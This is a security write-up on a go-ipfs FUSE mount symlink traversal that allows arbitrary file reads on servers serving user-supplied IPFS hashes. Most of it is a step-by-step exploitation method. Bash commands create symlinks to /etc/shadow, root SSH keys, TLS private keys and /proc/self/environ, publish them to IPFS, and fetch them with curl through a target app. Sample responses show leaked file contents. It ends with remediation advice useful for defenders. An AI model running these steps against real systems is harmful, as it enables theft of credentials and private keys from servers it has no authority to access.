# IPFS FUSE Mount Symlink Traversal to Arbitrary File Read (Supply-Side Path Traversal)

CVE: N/A (go-ipfs team declined to fix — known since 2018, Won't Fix)
Severity: P2 — Arbitrary file read via supply-side attack

## Overview

Go-ipfs FUSE mounting accesses IPFS nodes via local FS at `/ipfs/<hash>`. No sanitization/jailing of symlink targets → IPFS node may symlink anywhere on host FS.

Supply-side: attacker creates IPFS node with symlink from own machine, publishes to IPFS, references hash through target app. App resolves through FUSE mount → OS follows symlink with app's perms → returns target file. Malicious symlink arrives as trusted IPFS content, not via manipulated request param.

---

## Indicators of Vulnerability

- IPFS daemon with `--mount` or `--mount-ipfs` (`mount | grep ipfs` on server)
- App accepts user IPFS hashes, fetches through local mount path
- App process has elevated OS privileges (root)
- Version: go-ipfs ≤0.8.x (unpatched; Won't Fix)

```bash
curl http://target.example.com:5001/api/v0/version
mount | grep ipfs
# Look for URL patterns: target.example.com/ipfs/<hash>
```

---

## Exploitation Methodology

Attack from attacker's machine. No server write needed.

### Step 1: Create IPFS node with malicious symlink

```bash
mkdir poc
# Symlink target is resolved on SERVER, not attacker's machine
ln -s /etc/passwd ./poc/secret_file

ipfs add -r ./poc
# added Qm... poc/secret_file
# added Qm... poc   ← use this directory hash

ipfs pin add <hash_of_poc_directory>
```

### Step 2: Trigger resolution through target app

```bash
curl https://target.example.com/<hash_of_poc_directory>/secret_file
# Returns: contents of /etc/passwd from the target host
```

### Step 3: Escalate to higher-value targets

```bash
# SSL/TLS private key
ln -s /etc/letsencrypt/live/target.example.com/privkey.pem ./poc/sslkey

# SSH private key for root
ln -s /root/.ssh/id_rsa ./poc/sshkey

# Shadow password file
ln -s /etc/shadow ./poc/shadow

# Process environment
ln -s /proc/self/environ ./poc/env

ipfs add -r ./poc
curl https://target.example.com/<new_hash>/sslkey
```

---

## Example Requests

```
GET /<hash_of_poc_directory>/secret_file HTTP/1.1
Host: target.example.com

HTTP/1.1 200 OK
root:x:0:0:root:/root:/bin/bash
...
```

```
GET /<hash_of_poc_directory>/sslkey HTTP/1.1

-----BEGIN PRIVATE KEY-----
MIIEvQIBADANBgkqhkiG9w0BAQEFAASC...
-----END PRIVATE KEY-----
```

---

## Key Takeaways

- **Supply-side attack surface:** payload injected from attacker's machine, not target's upload/request interface. Standard input validation defenses don't apply.
- **Scope = process privilege:** every file readable by app's OS user is exfiltrable. Root apps fully exposed.
- **FUSE vs API distinction:** API-based IPFS gateways don't resolve symlinks at OS level — not affected. Only FUSE-mounted vulnerable.
- **`bazil.org/fuse` no symlink jailing:** unlike osxfuse (`jail_symlinks`), doesn't restrict symlinks to mount namespace.
- **Won't Fix:** go-ipfs team aware since 2018. Apps should avoid serving FUSE-mounted IPFS for user hashes.
- **Remediation:** disable FUSE mounting for user-served IPFS; use API-based gateway.
